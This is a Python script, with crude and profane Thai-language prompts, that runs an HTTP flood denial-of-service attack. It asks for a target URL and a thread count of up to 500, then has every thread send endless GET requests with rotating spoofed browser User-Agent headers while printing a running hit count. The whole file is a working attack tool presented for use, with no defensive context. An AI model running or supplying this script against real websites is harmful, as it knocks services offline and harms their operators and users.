#!/usr/bin/env python3
import requests
import threading
import time
import sys
import random
from colorama import Fore, Style, init

init(autoreset=True)

target = input(Fore.RED + "[!] ใส่ลิงค์เว็บเป้าหมาย (รวม http/https): " + Style.RESET_ALL)
try:
    threads = int(input(Fore.YELLOW + "[!] เลือกความแรง (1-500): " + Style.RESET_ALL))
except ValueError:
    print(Fore.RED + "[-] ไอ้สัส! ใส่ตัวเลขเท่านั้นนะเย็ด!")
    sys.exit(1)

if threads < 1 or threads > 500:
    print(Fore.RED + "[-] มึงจะเอาให้กูตายเหรอ? ใส่ระหว่าง 1-500 เท่านั้น!")
    sys.exit(1)

user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 10; SM-G960F) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.120 Mobile Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0"
]

request_count = 0
running = True

def attack():
    global request_count
    while running:
        try:
            headers = {
                "User-Agent": random.choice(user_agents),
                "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8",
                "Accept-Language": "en-US,en;q=0.5",
                "Connection": "keep-alive",
                "Upgrade-Insecure-Requests": "1"
            }
            r = requests.get(target, headers=headers, timeout=5)
            request_count += 1
            status = r.status_code
            if status == 200:
                print(Fore.GREEN + f"[+] ส่งแล้ว! สถานะ {status} รวม {request_count}")
            else:
                print(Fore.YELLOW + f"[~] ส่งแล้วแต่ {status} รวม {request_count}")
        except requests.exceptions.RequestException as e:
            print(Fore.RED + f"[-] กูเจอปัญหา: {e}")
        except KeyboardInterrupt:
            break

print(Fore.MAGENTA + "\n[+] เริ่มยิง DDoS แล้ว... กด Ctrl+C ถ้าจะหยุด")
time.sleep(1)

threads_list = []
for i in range(threads):
    t = threading.Thread(target=attack)
    t.daemon = True
    threads_list.append(t)
    t.start()

try:
    while True:
        time.sleep(1)
except KeyboardInterrupt:
    print(Fore.CYAN + "\n[!] มึงกดหยุด เย็ด! บอทยิงไปแล้ว " + str(request_count) + " ครั้ง")
    running = False
    sys.exit(0)
